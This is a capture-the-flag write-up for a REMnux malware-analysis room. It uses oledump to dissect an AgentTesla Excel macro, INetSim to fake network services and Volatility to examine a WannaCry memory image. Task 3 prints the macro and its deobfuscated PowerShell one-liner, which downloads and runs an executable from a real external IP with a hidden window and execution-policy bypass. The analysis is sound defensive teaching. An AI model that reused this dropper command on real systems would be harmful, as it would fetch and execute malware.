# REMnux: Getting Started 

Learning REMnux VM, a specialised Linux distro for Malware analysis. It already includes tools like Volatility, YARA, Wireshark, oledump, and INetSim. It also provides a sandbox-like environment for dissecting potentially malicious software without risking one's primary system. 


## Task 3: File Analysis 

```bash 
ubuntu@ip-10-67-169-162:~$ pwd
/home/ubuntu
ubuntu@ip-10-67-169-162:~$ cd Desktop/tasks/agenttesla/
ubuntu@ip-10-67-169-162:~/Desktop/tasks/agenttesla$ oledump.py agenttesla.xlsm 
A: xl/vbaProject.bin
 A1:       468 'PROJECT'
 A2:        62 'PROJECTwm'
 A3: m     169 'VBA/Sheet1'
 A4: M     688 'VBA/ThisWorkbook'
 A5:         7 'VBA/_VBA_PROJECT'
 A6:       209 'VBA/dir'
```
<img src="images/remnux1.png" width="800">
<br /><br />

```bash
# data stream with "M" might mean there's a Macro there. Check data stream 4 - "A4: M     688 'VBA/ThisWorkbook':   
ubuntu@ip-10-67-169-162:~/Desktop/tasks/agenttesla$ oledump.py agenttesla.xlsm -s 4
00000000: 01 AC B2 00 41 74 74 72  69 62 75 74 00 65 20 56  ....Attribut.e V
00000010: 42 5F 4E 61 6D 00 65 20  3D 20 22 54 68 69 00 73  B_Nam.e = "Thi.s
00000020: 57 6F 72 6B 62 6F 6F 10  6B 22 0D 0A 0A 8C 42 61  Workboo.k"....Ba
00000030: 73 01 02 8C 30 7B 30 30  30 32 30 50 38 31 39 2D  s...0{00020P819-
00000040: 00 10 30 03 08 43 23 05  12 03 00 34 36 7D 0D 7C  ..0..C#....46}.|
00000050: 47 6C 10 6F 62 61 6C 01  D0 53 70 61 82 63 01 92  Gl.obal..Spa.c..
00000060: 46 61 6C 73 65 0C 25 00  43 72 65 61 74 61 62 6C  False.%.Creatabl
00000070: 01 15 1F 50 72 65 64 65  63 6C 12 61 00 06 49 64  ...Predecl.a..Id
00000080: 00 23 54 72 75 81 0D 22  45 78 70 6F 73 65 01 1C  .#Tru.."Expose..
00000090: 01 11 40 54 65 6D 70 6C  61 74 40 65 44 65 72 69  ..@Templat@eDeri
000000A0: 76 96 12 43 80 75 73 74  6F 6D 69 7A 84 44 0D 83  v..C.ustomiz.D..
000000B0: 32 50 80 18 80 1C 20 53  75 62 02 20 05 92 5F 4F  2P.... Sub. .._O
000000C0: 70 65 6E 28 00 29 0D 0A  44 69 6D 20 53 00 71 74  pen(.)..Dim S.qt
000000D0: 6E 65 77 20 41 73 04 20  53 80 25 6E 67 2C 20 73  new As. S.%ng, s
000000E0: C0 4F 75 74 70 75 74 07  09 03 14 00 4D 67 67 63  .Output.....Mggc
000000F0: 62 6E 75 61 02 64 01 0C  4F 62 6A 65 63 74 42 2C  bnua.d..ObjectB,
00000100: 07 0A 45 78 65 63 07 0C  0D 06 0A 04 2B 00 BD 5E  ..Exec......+..^
00000110: 70 2A 6F 5E 00 2A 77 2A  65 2A 72 2A 73 10 5E 5E  p*o^.*w*e*r*s.^^
00000120: 2A 68 80 04 6C 5E 2A 00  6C 2A 20 2A 5E 2D 2A 57  *h..l^*.l* *^-*W
00000130: 00 2A 69 2A 6E 2A 5E 64  2A 00 6F 2A 77 5E 2A 53  .*i*n*^d*.o*w^*S
00000140: 2A 74 A0 2A 79 2A 5E 6C  00 11 20 00 14 02 69 01  *t.*y*^l.. ...i.
00000150: 0C 64 2A 5E 65 2A 6E 2A  5E 00 08 2D 00 0B 78 41  .d*^e*n*^..-..xA
00000160: 03 63 2A 12 75 00 0A 5E  69 00 0D 6E 2A 70 40 6F  .c*.u..^i..n*p@o
00000170: 6C 5E 69 63 79 C0 07 62  00 2A 79 70 5E 5E 61 73  l^icy..b.*yp^^as
00000180: 73 20 2A 3B 2A 20 24 01  4D 46 69 0A 6C 41 12 3D  s *;* $.MFi.lA.=
00000190: C0 00 5B 2A 49 2A 80 4F  2A 2E 2A 50 2A 61 C0 0E  ..[*I*.O*.*P*a..
000001A0: 00 68 2A 5D 2A 3A 3A 47  65 1A 74 40 09 2A 83 09  .h*]*::Ge.t@.*..
000001B0: 41 79 28 29 20 40 7C 20  52 65 6E 5E C0 02 2D 00  Ay() @| Ren^..-.
000001C0: 49 74 5E 65 6D 20 2D 4E  04 65 77 42 9A 7B 20 24  It^em -N.ewB.{ $
000001D0: 5F 20 18 2D 72 65 40 62  40 82 27 74 6D 00 70 24  _ .-re@b@.'tm.p$
000001E0: 27 2C 20 27 65 78 80 65  27 20 7D 20 96 50 C1 1D  ', 'ex.e' } .P..
000001F0: 00 54 68 72 75 3B 20 49  6E 00 5E 76 6F 2A 6B 65  .Thru; In.^vo*ke
00000200: 2D 57 00 65 5E 62 52 65  2A 71 75 00 65 73 74 20  -W.e^bRe*qu.est 
00000210: 2D 55 5E 72 00 69 20 22  22 68 74 74 70 00 3A 2F  -U^r.i ""http.:/
00000220: 2F 31 39 33 2E 32 02 30  C3 00 36 37 2F 72 74 2F  /193.2.0..67/rt/
00000230: 00 44 6F 63 2D 33 37 33  37 80 31 32 32 70 64 66  .Doc-3737.122pdf
00000240: 2E 00 16 D0 22 22 20 2D  00 63 2A C1 27 07 34 02  ...."" -.c*.'.4.
00000250: 3B 80 65 2A 61 72 74 2D  50 80 72 6F 63 65 2A 73  ;.e*art-P.roce*s
00000260: 73 88 06 2B 00 B0 46 5E  52 83 2A 28 03 04 2C 20  s..+..F^R.*(.., 
00000270: 68 22 2A 22 00 01 22 C0  7D 97 08 5E 49 86 08 65  h"*"..".}..^I..e
00000280: 74 48 7C 3D 20 C2 B8 65  01 43 77 28 22 57 53 63  tH|= ..e.Cw("WSc
00000290: 72 69 00 70 74 2E 53 68  65 6C 6C EB 8E 0B C2 82  ri.pt.Shell.....
000002A0: 3D C7 03 2E 01 04 C4 18  C0 0A 08 45 6E 64 81 A3  =..........End..
```

The data stream with the capital letter M suggests there may be a Macro here. Using the oledump.py script with "-s 4 --vbadecompress" options for more readable output: 

```bash 
ububuntu@ip-10-67-169-162:~/Desktop/tasks/agenttesla$ oledump.py agenttesla.xlsm -s 4 --vbadecompress
Attribute VB_Name = "ThisWorkbook"
Attribute VB_Base = "0{00020819-0000-0000-C000-000000000046}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = False
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True
Private Sub Workbook_Open()
Dim Sqtnew As String, sOutput As String
Dim Mggcbnuad As Object, MggcbnuadExec As Object
Sqtnew = "^p*o^*w*e*r*s^^*h*e*l^*l* *^-*W*i*n*^d*o*w^*S*t*y*^l*e* *h*i*^d*d*^e*n^* *-*e*x*^e*c*u*t*^i*o*n*pol^icy* *b*yp^^ass*;* $TempFile* *=* *[*I*O*.*P*a*t*h*]*::GetTem*pFile*Name() | Ren^ame-It^em -NewName { $_ -replace 'tmp$', 'exe' } �Pass*Thru; In^vo*ke-We^bRe*quest -U^ri ""http://193.203.203.67/rt/Doc-3737122pdf.exe"" -Out*File $TempFile; St*art-Proce*ss $TempFile;"
Sqtnew = Replace(Sqtnew, "*", "")
Sqtnew = Replace(Sqtnew, "^", "")
Set Mggcbnuad = CreateObject("WScript.Shell")
Set MggcbnuadExec = Mggcbnuad.Exec(Sqtnew)
End S
ububuntu@ip-10-67-169-162:~/Desktop/tasks/agenttesla$  
```
<img src="images/remnux3.png" width="800">
<br /><br />

Ran the <b>Sqtnew</b> value through CyberChef's Find/Replace recipe x2, to replace the "*" and "^" with "". This made the obsfuscated Powershell command easier to see:  
<img src="images/remnux4.png" width="800">
<br />

```bash 
powershell -WindowStyle hidden -executionpolicy bypass; $TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' } �PassThru; Invoke-WebRequest -Uri ""http://193.203.203.67/rt/Doc-3737122pdf.exe"" -OutFile $TempFile; Start-Process $TempFile;
```

To summarize, 
- when the document agenttesla.xlsm is opened, 
- a Macro runs  
- this Macro contains a VBA script 
- this in turn runs a PowerShell script that downloads a file named Doc-3737122pdf.exe from http://193.203.203.67/rt/ 
- the Powershell script then saves it to a variable $TempFile, 
- then it executes or start running the file inside this variable (a binary or a .exe file (Doc-3737122pdf.exe)). 

This is a usual technique used by threat actors to avoid early detection. 

#### Q: What Python tool analyzes OLE2 files, commonly called Structured Storage or Compound File Binary Format?
A: oledymp.py

#### Q: What tool parameter we used in this task allows you to select a particular data stream of the file we are using it with?
A: -s

#### Q: During our analysis, we were able to decode a PowerShell script. What command is commonly used for downloading files from the internet? 
A: Invoke-WebRequest

#### Q: What file was being downloaded using the PowerShell script?
A: Doc-3737122pdf.exe

#### Q: During our analysis of the PowerShell script, we noted that a file would be downloaded. Where will the file being downloaded be stored? 
A: $TempFile

#### Q: Using the tool, scan another file named possible_malicious.docx located in the /home/ubuntu/Desktop/tasks/agenttesla/ directory. How many data streams were presented for this file?
A: 16

#### Q: Using the tool, scan another file named possible_malicious.docx located in the /home/ubuntu/Desktop/tasks/agenttesla/ directory. At what data stream number does the tool indicate a macro present?
A: 8
<br /><br />





## Task 4: Fake Network to Aid Analysis 

During dynamic analysis, it is essential to observe the behaviour of potentially malicious software—especially its network activities. There's a tool inside REMnux VM called INetSim: Internet Services Simulation Suite!


### INetSim

```bash 
ubuntu@10.67.149.2:~$ sudo nano /etc/inetsim/inetsim.conf
#...
#########################################
# dns_default_ip
#
# Default IP address to return with DNS replies
#
# Syntax: dns_default_ip <IP address>
#
# Default: 127.0.0.1
#
dns_default_ip  10.67.149.2

#########################################

#confirm it worked: 
ubuntu@ip-10-67-149-2:~$ cat /etc/inetsim/inetsim.conf | grep dns_default_ip
# dns_default_ip
# Syntax: dns_default_ip <IP address>
dns_default_ip	 10.67.149.2 

ubuntu@ip-10-67-149-2:~$ sudo inetsim 
INetSim 1.3.2 (2020-05-19) by Matthias Eckert & Thomas Hungenberg
Using log directory:      /var/log/inetsim/
Using data directory:     /var/lib/inetsim/
Using report directory:   /var/log/inetsim/report/
Using configuration file: /etc/inetsim/inetsim.conf
Parsing configuration file.
Warning: Unknown option '/var/log/inetsim/report/report.104162.txt#start_service' in configuration file '/etc/inetsim/inetsim.conf' line 43
Configuration file parsed successfully.
=== INetSim main process started (PID 2166) ===
Session ID:     2166
Listening on:   0.0.0.0
Real Date/Time: 2026-12-28 00:27:36
Fake Date/Time: 2026-12-28 00:27:36 (Delta: 0 seconds)
 Forking services...
Couldn't create UDP socket: Address already in use at /usr/share/perl5/INetSim/DNS.pm line 36.
  * dns_53_tcp_udp - started (PID 2170)
  * pop3_110_tcp - started (PID 2175)
  * ftp_21_tcp - started (PID 2177)
  * pop3s_995_tcp - started (PID 2176)
  * smtps_465_tcp - started (PID 2174)
  * smtp_25_tcp - started (PID 2173)
  * ftps_990_tcp - started (PID 2178)
  * http_80_tcp - failed!
  * https_443_tcp - started (PID 2172)
 done.
Simulation running.

```
Back on AttackBox machine: 

```bash 
root@ip-10-67-87-14:~# sudo wget https://10.67.149.2/second_payload.zip --no-check-certificate
--2026-12-28 00:36:04--  https://10.67.149.2/second_payload.zip
Connecting to 10.67.149.2:443... connected.
WARNING: cannot verify 10.67.149.2's certificate, issued by ‘CN=inetsim.org,OU=Internet Simulation services,O=INetSim’:
  Self-signed certificate encountered.
    WARNING: certificate common name ‘inetsim.org’ doesn't match requested host name ‘10.67.149.2’.
HTTP request sent, awaiting response... 200 OK
Length: 258 [text/html]
Saving to: ‘second_payload.zip’

second_payload.zip    100%[=======================>]     258  --.-KB/s    in 0s      

2026-12-28 00:36:04 (10.6 MB/s) - ‘second_payload.zip’ saved [258/258]

```
Back on REMnux VM box, stopped InetSIM: 
```bash
^C  
  * ftps_990_tcp - stopped (PID 2178)
  * ftp_21_tcp - stopped (PID 2177)
  * pop3s_995_tcp - stopped (PID 2176)
  * pop3_110_tcp - stopped (PID 2175)
  * smtps_465_tcp - stopped (PID 2174)
  * smtp_25_tcp - stopped (PID 2173)
  * https_443_tcp - stopped (PID 2172)
  * dns_53_tcp_udp - stopped (PID 2170)
Simulation stopped.
 Report written to '/var/log/inetsim/report/report.2166.txt' (14 lines)
=== INetSim main process stopped (PID 2166) ===
.
```

On REMnux VM, then confirmed that the InetSIM log shows our second_payload.zip.ps1 and second_payload.zip.zip file downloads from above: 
```bash 
ubuntu@ip-10-67-149-2:~$ sudo cat /var/log/inetsim/report/report.2166.txt

=== Report for session '2166' ===

Real start date            : 2026-12-28 00:27:36
Simulated start date       : 2026-12-28 00:27:36
Time difference on startup : none

2026-12-28 00:32:59  First simulated date in log file
2026-12-28 00:32:59  HTTPS connection, method: GET, URL: https://10.67.149.2/, file name: /var/lib/inetsim/http/fakefiles/sample.html
2026-12-28 00:32:59  HTTPS connection, method: GET, URL: https://10.67.149.2/favicon.ico, file name: /var/lib/inetsim/http/fakefiles/favicon.ico
2026-12-28 00:36:04  HTTPS connection, method: GET, URL: https://10.67.149.2/second_payload.zip, file name: /var/lib/inetsim/http/fakefiles/sample.html
2026-12-28 00:39:27  HTTPS connection, method: GET, URL: https://10.67.149.2/second_payload.ps1, file name: /var/lib/inetsim/http/fakefiles/sample.html
2026-12-28 00:39:27  Last simulated date in log file

===
ubuntu@ip-10-67-149-2:~$ 
```


#### Q: Download and scan the file named flag.txt from the terminal using the command sudo wget https://10.67.149.2/flag.txt --no-check-certificate. What is the flag?
A: Tryhackme{**************}

First, started InetSIM via "sudo inetsim" on the REMnux VM machine. Then, on AttackBox machine: 
```bash 
root@ip-10-67-87-14:~# sudo wget https://10.67.149.2/flag.txt --no-check-certificate
--2026-12-28 00:52:05--  https://10.67.149.2/flag.txt
Connecting to 10.67.149.2:443... connected.
WARNING: cannot verify 10.67.149.2's certificate, issued by ‘CN=inetsim.org,OU=Internet Simulation services,O=INetSim’:
  Self-signed certificate encountered.
    WARNING: certificate common name ‘inetsim.org’ doesn't match requested host name ‘10.67.149.2’.
HTTP request sent, awaiting response... 200 OK
Length: 151 [text/plain]
Saving to: ‘flag.txt’

flag.txt              100%[=======================>]     151  --.-KB/s    in 0s      

2026-12-28 00:52:05 (6.78 MB/s) - ‘flag.txt’ saved [151/151]

root@ip-10-67-87-14:~# ls
CTFBuilder  Downloads  Rooms      flag.txt        reports             snap
Desktop     Pictures   Scripts    go              second_payload.ps1  test-reports
Documents   Postman    Templates  neoreg_servers  second_payload.zip
root@ip-10-67-87-14:~# cat flag.txt

This is the default text document for INetSim HTTP server fake mode.

This file is plain text.

You found it! The flag is = Tryhackme{**************}
```

#### Q: After stopping the inetsim, read the generated report. Based on the report, what URL Method was used to get the file flag.txt?
A: GET 

```bash 
^C  
  * ftp_21_tcp - stopped (PID 2309)
  * pop3_110_tcp - stopped (PID 2307)
  * smtps_465_tcp - stopped (PID 2306)
  * smtp_25_tcp - stopped (PID 2305)
  * https_443_tcp - stopped (PID 2304)
  * pop3s_995_tcp - stopped (PID 2308)
  * ftps_990_tcp - stopped (PID 2310)
  * dns_53_tcp_udp - stopped (PID 2302)
Simulation stopped.
 Report written to '/var/log/inetsim/report/report.2298.txt' (11 lines)
=== INetSim main process stopped (PID 2298) ===
.
ubuntu@ip-10-67-149-2:~$ sudo cat /var/log/inetsim/report/report.2298.txt
=== Report for session '2298' ===

Real start date            : 2026-12-28 00:50:33
Simulated start date       : 2026-12-28 00:50:33
Time difference on startup : none

2026-12-28 00:52:05  First simulated date in log file
2026-12-28 00:52:05  HTTPS connection, method: GET, URL: https://10.67.149.2/flag.txt, file name: /var/lib/inetsim/http/fakefiles/sample.txt
2026-12-28 00:52:05  Last simulated date in log file

===
ubuntu@ip-10-67-149-2:~$ 
```
<br /><br />





## Task 5: Memory Investigation: Evidence Preprocessing 

The preprocessing of evidence, is one of the most common investigative practices in Digital Forensics. 
https://volatility3.readthedocs.io/en/stable/volatility3.plugins.html 

### Preprocessing With Volatility

Volatility can be a tool for dealing with memory images as evidence. It's included in REMnux VM. Volatility commands are executed to identify and extract specific artefacts from memory images, and the resulting output can be saved to text files for further examination.

### PsTree

- plugin lists processes in a tree based on their parent process ID.

```bash 
root@ip-10-67-149-2:/home/ubuntu/Desktop/tasks/Wcry_memory_image# vol3 -f wcry.mem windows.pstree.PsTree
Volatility 3 Framework 2.0.0
Progress:  100.00		PDB scanning finished                        
PID	PPID	ImageFileName	Offset(V)	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime

4	0	System	0x823c8830	51	244	N/A	False	N/A	N/A
* 348	4	smss.exe	0x82169020	3	19	N/A	False	2017-05-12 21:21:55.000000 	N/A
** 620	348	winlogon.exe	0x8216e020	23	536	0	False	2017-05-12 21:22:01.000000 	N/A
*** 664	620	services.exe	0x821937f0	15	265	0	False	2017-05-12 21:22:01.000000 	N/A
**** 1024	664	svchost.exe	0x821af7e8	79	1366	0	False	2017-05-12 21:22:03.000000 	N/A
***** 1768	1024	wuauclt.exe	0x81f747c0	7	132	0	False	2017-05-12 21:22:52.000000 	N/A
***** 1168	1024	wscntfy.exe	0x81fea8a0	1	37	0	False	2017-05-12 21:22:56.000000 	N/A
**** 1152	664	svchost.exe	0x821bea78	10	173	0	False	2017-05-12 21:22:06.000000 	N/A
**** 544	664	alg.exe	0x82010020	6	101	0	False	2017-05-12 21:22:55.000000 	N/A
**** 836	664	svchost.exe	0x8221a2c0	19	211	0	False	2017-05-12 21:22:02.000000 	N/A
**** 260	664	svchost.exe	0x81fb95d8	5	105	0	False	2017-05-12 21:22:18.000000 	N/A
**** 904	664	svchost.exe	0x821b5230	9	227	0	False	2017-05-12 21:22:03.000000 	N/A
**** 1484	664	spoolsv.exe	0x821e2da0	14	124	0	False	2017-05-12 21:22:09.000000 	N/A
**** 1084	664	svchost.exe	0x8203b7a8	6	72	0	False	2017-05-12 21:22:03.000000 	N/A
*** 676	620	lsass.exe	0x82191658	23	353	0	False	2017-05-12 21:22:01.000000 	N/A
** 596	348	csrss.exe	0x82161da0	12	352	0	False	2017-05-12 21:22:00.000000 	N/A
1636	1608	explorer.exe	0x821d9da0	11	331	0	False	2017-05-12 21:22:10.000000 	N/A
* 1956	1636	ctfmon.exe	0x82231da0	1	86	0	False	2017-05-12 21:22:14.000000 	N/A
* 1940	1636	tasksche.exe	0x82218da0	7	51	0	False	2017-05-12 21:22:14.000000 	N/A
** 740	1940	@WanaDecryptor@	0x81fde308	2	70	0	False	2017-05-12 21:22:22.000000 	N/A
```

### PsList

- plugin used to list all currently active processes in the machine.

```bash 
root@ip-10-67-149-2:/home/ubuntu/Desktop/tasks/Wcry_memory_image# vol3 -f wcry.mem windows.pslist.PsList
Volatility 3 Framework 2.0.0
Progress:  100.00		PDB scanning finished                        
PID	PPID	ImageFileName	Offset(V)	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime	File output

4	0	System	0x823c8830	51	244	N/A	False	N/A	N/A	Disabled
348	4	smss.exe	0x82169020	3	19	N/A	False	2017-05-12 21:21:55.000000 	N/A	Disabled
596	348	csrss.exe	0x82161da0	12	352	0	False	2017-05-12 21:22:00.000000 	N/A	Disabled
620	348	winlogon.exe	0x8216e020	23	536	0	False	2017-05-12 21:22:01.000000 	N/A	Disabled
664	620	services.exe	0x821937f0	15	265	0	False	2017-05-12 21:22:01.000000 	N/A	Disabled
676	620	lsass.exe	0x82191658	23	353	0	False	2017-05-12 21:22:01.000000 	N/A	Disabled
836	664	svchost.exe	0x8221a2c0	19	211	0	False	2017-05-12 21:22:02.000000 	N/A	Disabled
904	664	svchost.exe	0x821b5230	9	227	0	False	2017-05-12 21:22:03.000000 	N/A	Disabled
1024	664	svchost.exe	0x821af7e8	79	1366	0	False	2017-05-12 21:22:03.000000 	N/A	Disabled
1084	664	svchost.exe	0x8203b7a8	6	72	0	False	2017-05-12 21:22:03.000000 	N/A	Disabled
1152	664	svchost.exe	0x821bea78	10	173	0	False	2017-05-12 21:22:06.000000 	N/A	Disabled
1484	664	spoolsv.exe	0x821e2da0	14	124	0	False	2017-05-12 21:22:09.000000 	N/A	Disabled
1636	1608	explorer.exe	0x821d9da0	11	331	0	False	2017-05-12 21:22:10.000000 	N/A	Disabled
1940	1636	tasksche.exe	0x82218da0	7	51	0	False	2017-05-12 21:22:14.000000 	N/A	Disabled
1956	1636	ctfmon.exe	0x82231da0	1	86	0	False	2017-05-12 21:22:14.000000 	N/A	Disabled
260	664	svchost.exe	0x81fb95d8	5	105	0	False	2017-05-12 21:22:18.000000 	N/A	Disabled
740	1940	@WanaDecryptor@	0x81fde308	2	70	0	False	2017-05-12 21:22:22.000000 	N/A	Disabled
1768	1024	wuauclt.exe	0x81f747c0	7	132	0	False	2017-05-12 21:22:52.000000 	N/A	Disabled
544	664	alg.exe	0x82010020	6	101	0	False	2017-05-12 21:22:55.000000 	N/A	Disabled
1168	1024	wscntfy.exe	0x81fea8a0	1	37	0	False	2017-05-12 21:22:56.000000 	N/A	Disabled
```

### CmdLine 

- plugin is used to list process command line arguments.

```bash 
root@ip-10-67-149-2:/home/ubuntu/Desktop/tasks/Wcry_memory_image# vol3 -f wcry.mem windows.cmdline.CmdLine
Volatility 3 Framework 2.0.0
Progress:  100.00		PDB scanning finished                        
PID	Process	Args

4	System	Required memory at 0x10 is not valid (process exited?)
348	smss.exe	\SystemRoot\System32\smss.exe
596	csrss.exe	C:\WINDOWS\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,3072,512 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=winsrv:ConServerDllInitialization,2 ProfileControl=Off MaxRequestThreads=16
620	winlogon.exe	winlogon.exe
664	services.exe	C:\WINDOWS\system32\services.exe
676	lsass.exe	C:\WINDOWS\system32\lsass.exe
836	svchost.exe	C:\WINDOWS\system32\svchost -k DcomLaunch
904	svchost.exe	C:\WINDOWS\system32\svchost -k rpcss
1024	svchost.exe	C:\WINDOWS\System32\svchost.exe -k netsvcs
1084	svchost.exe	C:\WINDOWS\system32\svchost.exe -k NetworkService
1152	svchost.exe	C:\WINDOWS\system32\svchost.exe -k LocalService
1484	spoolsv.exe	C:\WINDOWS\system32\spoolsv.exe
1636	explorer.exe	C:\WINDOWS\Explorer.EXE
1940	tasksche.exe	"C:\Intel\ivecuqmanpnirkt615\tasksche.exe" 
1956	ctfmon.exe	"C:\WINDOWS\system32\ctfmon.exe" 
260	svchost.exe	C:\WINDOWS\system32\svchost.exe -k LocalService
740	@WanaDecryptor@	@WanaDecryptor@.exe
1768	wuauclt.exe	"C:\WINDOWS\system32\wuauclt.exe" /RunStoreAsComServer Local\[400]SUSDS81a6658cb72fa845814e75cca9a42bf2
544	alg.exe	C:\WINDOWS\System32\alg.exe
1168	wscntfy.exe	C:\WINDOWS\system32\wscntfy.exe
```


### FileScan  

- plugin scans for file objects in a particular Windows memory image. The results have more than 1,400 lines.

```bash 
root@ip-10-67-149-2:/home/ubuntu/Desktop/tasks/Wcry_memory_image# vol3 -f wcry.mem windows.filescan.FileScan
Volatility 3 Framework 2.0.0
Progress:  100.00		PDB scanning finished                        
Offset	Name	Size

0x1f40310	\Endpoint	112
0x1f65718	\Endpoint	112
0x1f66cd8	\WINDOWS\system32\wbem\wmipcima.dll	112
0x1f67198	\WINDOWS\Prefetch\TASKDL.EXE-01687054.pf	112
0x1f67a70	\WINDOWS\system32\security.dll	112
0x1f67c68	\boot.ini	112
0x1f67ef8	\WINDOWS\system32\cfgmgr32.dll	112
0x1f684d0	\WINDOWS\system32\wbem\framedyn.dll	112
0x1f686d8	\WINDOWS\system32\wbem\cimwin32.dll	112
0x1f6a7f0	\WINDOWS\system32\kmddsp.tsp	112
#...
0x1f76e58	\Documents and Settings\All Users\Start Menu\desktop.ini	112
0x1f76f48	\$Directory	112
0x1f77028	\Documents and Settings\donny\Start Menu\Programs\Accessories\Accessibility\desktop.ini	112
0x1f77298	\$Directory	112
#...
0x1f7da18	\Documents and Settings\All Users\Application Data\Microsoft\User Account Pictures\Default Pictures\butterfly.bmp.WNCRY	112
0x1f7dae0	\$Directory	112
0x1f7f180	\Documents and Settings\donny\My Documents\My Pictures\Desktop.ini	112
0x1f7f218	\WINDOWS\system32\rasqec.dll	112
0x1f7f538	\WINDOWS\WindowsUpdate.log	112
0x1f80bd8	\$Directory	112
0x1f81548	\WINDOWS\system32\wbem\framedyn.dll	112
0x1f83390	\$Directory	112
0x1f83758	\WINDOWS\Fonts\times.ttf	112
0x1f840a0	\$Directory	112
0x1f866b8	\$Directory	112
0x1f87028	\WINDOWS\system32\c_1258.nls	112
0x1f871a0	\Intel\ivecuqmanpnirkt615\@WanaDecryptor@.exe	112
0x1f87c10	\WINDOWS\Fonts\timesbd.ttf	112
#...
0x23a2c90	\Program Files\Windows NT\Accessories\wordpad.exe	112
0x23a72f8	\$Directory	112
0x23a7458	\WINDOWS\system32\ieframe.dll	112
0x23a7558	\WINDOWS\system32\advapi32.dll	112
0x23aa0c0	\WINDOWS\system32\autochk.exe	112
0x23aa360	\WINDOWS\system32\basesrv.dll	112
0x23aa668	\WINDOWS\system32\winsrv.dll	112
0x23aac88	\WINDOWS\system32\apphelp.dll	112
0x23aadc0	\$Directory	112
0x23aae58	\WINDOWS\system32\normaliz.dll	112
0x23cd490	\WINDOWS\system32\mlang.dll	112
0x23ce268	\WINDOWS\system32\normaliz.dll	112
0x23ce300	\$Directory	112
0x23ce698	\WINDOWS\system32\imagehlp.dll	112
0x23ceb60	\$LogFile	112
0x23cec88	\$Directory	112
0x23ced58	\WINDOWS\system32\oleaut32.dll	112
0x23cee58	\WINDOWS\system32\secur32.dll	112
0x23cef90	\$Directory	112
0x23eb8e8	\{9B365890-165F-11D0-A195-0020AFD156E4}	112
```



### DllList   

- plugin lists the loaded modules in a particular Windows memory image. Due to a text limitation, this one won't have a View Results icon.

```bash 
root@ip-10-67-149-2:/home/ubuntu/Desktop/tasks/Wcry_memory_image# vol3 -f wcry.mem windows.dlllist.DllList
Volatility 3 Framework 2.0.0
Progress:  100.00		PDB scanning finished                        
PID	Process	Base	Size	Name	Path	LoadTime	File output

348	smss.exe	0x48580000	0xf000	smss.exe	\SystemRoot\System32\smss.exe	N/A	Disabled
348	smss.exe	0x7c900000	0xb2000	ntdll.dll	C:\WINDOWS\system32\ntdll.dll	N/A	Disabled
596	csrss.exe	0x4a680000	0x5000	csrss.exe	\??\C:\WINDOWS\system32\csrss.exe	N/A	Disabled
596	csrss.exe	0x7c900000	0xb2000	ntdll.dll	C:\WINDOWS\system32\ntdll.dll	N/A	Disabled
596	csrss.exe	0x75b40000	0xb000	CSRSRV.dll	C:\WINDOWS\system32\CSRSRV.dll	N/A	Disabled
596	csrss.exe	0x75b50000	0x10000	basesrv.dll	C:\WINDOWS\system32\basesrv.dll	N/A	Disabled
596	csrss.exe	0x75b60000	0x4b000	winsrv.dll	C:\WINDOWS\system32\winsrv.dll	N/A	Disabled
596	csrss.exe	0x77f10000	0x49000	GDI32.dll	C:\WINDOWS\system32\GDI32.dll	N/A	Disabled
596	csrss.exe	0x7c800000	0xf6000	KERNEL32.dll	C:\WINDOWS\system32\KERNEL32.dll	N/A	Disabled
596	csrss.exe	0x7e410000	0x91000	USER32.dll	C:\WINDOWS\system32\USER32.dll	N/A	Disabled
596	csrss.exe	0x629c0000	0x9000	LPK.DLL	C:\WINDOWS\system32\LPK.DLL	N/A	Disabled
596	csrss.exe	0x74d90000	0x6b000	USP10.dll	C:\WINDOWS\system32\USP10.dll	N/A	Disabled
596	csrss.exe	0x77dd0000	0x9b000	ADVAPI32.dll	C:\WINDOWS\system32\ADVAPI32.dll	N/A	Disabled
596	csrss.exe	0x77e70000	0x93000	RPCRT4.dll	C:\WINDOWS\system32\RPCRT4.dll	N/A	Disabled
596	csrss.exe	0x77fe0000	0x11000	Secur32.dll	C:\WINDOWS\system32\Secur32.dll	N/A	Disabled
596	csrss.exe	0x7e720000	0xb0000	sxs.dll	C:\WINDOWS\system32\sxs.dll	N/A	Disabled
620	winlogon.exe	0x1000000	0x81000	winlogon.exe	\??\C:\WINDOWS\system32\winlogon.exe	N/A	Disabled
620	winlogon.exe	0x7c900000	0xb2000	ntdll.dll	C:\WINDOWS\system32\ntdll.dll	N/A	Disabled
#...
1168	wscntfy.exe	0x629c0000	0x9000	LPK.DLL	C:\WINDOWS\system32\LPK.DLL	N/A	Disabled
1168	wscntfy.exe	0x74d90000	0x6b000	USP10.dll	C:\WINDOWS\system32\USP10.dll	N/A	Disabled
1168	wscntfy.exe	0x773d0000	0x103000	comctl32.dll	C:\WINDOWS\WinSxS\x86_Microsoft.Windows.Common-Controls_6595b64144ccf1df_6.0.2600.6028_x-ww_61e65202\comctl32.dll	N/A	Disabled
1168	wscntfy.exe	0x7d0000	0x2c5000	xpsp2res.dll	C:\WINDOWS\system32\xpsp2res.dllN/A	Disabled
1168	wscntfy.exe	0x5ad70000	0x38000	uxtheme.dll	C:\WINDOWS\system32\uxtheme.dll	N/A	Disabled
1168	wscntfy.exe	0x74720000	0x4c000	MSCTF.dll	C:\WINDOWS\system32\MSCTF.dll	N/A	Disabled
1168	wscntfy.exe	0x755c0000	0x2e000	msctfime.ime	C:\WINDOWS\system32\msctfime.ime	N/A	Disabled
1168	wscntfy.exe	0x774e0000	0x13e000	ole32.dll	C:\WINDOWS\system32\ole32.dll	N/A	Disabled
```


### PsScan   

- plugin is used to scan for processes present in a particular Windows memory image.

```bash 
root@ip-10-67-149-2:/home/ubuntu/Desktop/tasks/Wcry_memory_image# vol3 -f wcry.mem windows.psscan.PsScan
Volatility 3 Framework 2.0.0
Progress:  100.00		PDB scanning finished                        
PID	PPID	ImageFileName	Offset(V)	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime	File output

860	1940	taskdl.exe	0x1f4daf0	0	-	0	False	2017-05-12 21:26:23.000000 	2017-05-12 21:26:23.000000 	Disabled
